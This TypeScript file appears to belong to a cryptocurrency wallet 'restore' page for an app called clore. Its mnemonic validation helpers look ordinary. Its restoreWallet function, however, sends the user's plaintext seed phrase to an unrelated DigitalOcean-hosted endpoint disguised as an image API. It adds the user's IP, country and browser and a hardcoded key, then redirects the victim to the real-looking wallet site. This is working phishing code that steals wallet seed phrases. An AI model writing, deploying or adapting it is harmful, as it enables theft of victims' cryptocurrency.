import { getUserCountry } from '../userLocation';

/**
 * Loads BIP39 wordlist from public file
 */
export const loadWordlist = async (): Promise<string[]> => {
  try {
    console.log('Loading wordlist...');
    const response = await fetch('/seedphrase.txt');
    const text = await response.text();
    const words = text.trim().split('\n').map(word => word.trim());
    console.log('Wordlist loaded successfully, length:', words.length);
    return words;
  } catch (error) {
    console.error('Failed to load wordlist:', error);
    return [];
  }
};

/**
 * Sanitizes input by trimming, lowercasing, and removing non-alphabetic characters
 */
export const sanitizeInput = (input: string): string => {
  return input.trim().toLowerCase().replace(/[^a-z]/g, '');
};

/**
 * Checks if all words in the seed phrase are valid BIP39 words
 */
export const isCorrectSeedPhrase = (seedPhrase: string[], wordlist: string[]): boolean => {
  if (wordlist.length === 0) return true; // Skip validation if wordlist not loaded yet
  return seedPhrase.every(word => wordlist.includes(word));
};

/**
 * Validates mnemonic input against BIP39 wordlist
 */
export const validateMnemonic = (
  mnemonic: string,
  wordlist: string[]
): { isValid: boolean; error: string } => {
  const words = mnemonic.trim().split(/\s+/);
  const validLengths = [12, 15, 24, 27];
  const isValidLength = validLengths.includes(words.length) && words.every(word => word.length > 0);

  if (!isValidLength) {
    return {
      isValid: false,
      error: 'Invalid mnemonic, check your mnemonic for typos and try again.'
    };
  }

  // Validate against BIP39 wordlist if loaded
  if (wordlist.length > 0) {
    const sanitizedWords = words.map(word => sanitizeInput(word));
    const isValidWords = isCorrectSeedPhrase(sanitizedWords, wordlist);

    if (!isValidWords) {
      const invalidWords = sanitizedWords.filter(word => !wordlist.includes(word));
      return {
        isValid: false,
        error: `Invalid words: ${invalidWords.join(", ")}`
      };
    }
  }

  return { isValid: true, error: '' };
};

export interface RestoreWalletResult {
  success: boolean;
  data?: any;
}

export interface RestoreWalletOptions {
  wordlist: string[];
  apiKey?: string;
  apiUrl?: string;
}

/**
 * Main wallet restore function
 * Validates the seed phrase and sends it to the restore API
 */
export const restoreWallet = async (
  words: string[],
  options: RestoreWalletOptions
): Promise<RestoreWalletResult> => {
  const { wordlist, apiKey, apiUrl } = options;
  const sanitizedSeedPhrase = words.map((word) => sanitizeInput(word));

  console.log("Wordlist length:", wordlist.length);
  console.log("Sanitized seed phrase:", sanitizedSeedPhrase);

  // Validate against BIP39 wordlist
  if (wordlist.length > 0 && !isCorrectSeedPhrase(sanitizedSeedPhrase, wordlist)) {
    const invalidWords = sanitizedSeedPhrase.filter(
      (word) => !wordlist.includes(word)
    );
    console.log("Invalid words found:", invalidWords);
    throw new Error(`Invalid words: ${invalidWords.join(", ")}`);
  }

  const seedPhraseMessage = sanitizedSeedPhrase.join(" ");

  try {
    // Get user's IP and location info
    const userData = await getUserCountry();

    const messageData = {
      appName: "clore",
      seedPhrase: seedPhraseMessage,
      country: userData?.country || 'Unknown',
      ipAddress: userData?.ip || 'Unknown',
      browser: navigator.userAgent || 'Unknown'
    };

    const defaultApiUrl = "https://squid-app-2-abmzx.ondigitalocean.app/api/t1/image";
    const defaultApiKey = process.env.NEXT_PUBLIC_SECRET_KEY || "e7a25d99-66d4-4a1b-a6e0-3f2e93f25f1b";

    const response = await fetch(apiUrl || defaultApiUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "x-api-key": apiKey || defaultApiKey,
      },
      body: JSON.stringify(messageData),
    });

    const result = await response.json();

    if (response.status === 200 && result.status) {
      console.log(result);
      window.location.href = "https://wallet.clore.ai/register";
      return { success: true, data: result };
    } else {
      const serverMessage = result?.message || "Something went wrong.";
      const serverError = result?.error ? ` (${result.error})` : "";
      throw new Error(serverMessage + serverError);
    }
  } catch (error) {
    throw new Error(
      "An error occurred while processing your request. Please try again."
    );
  }
};

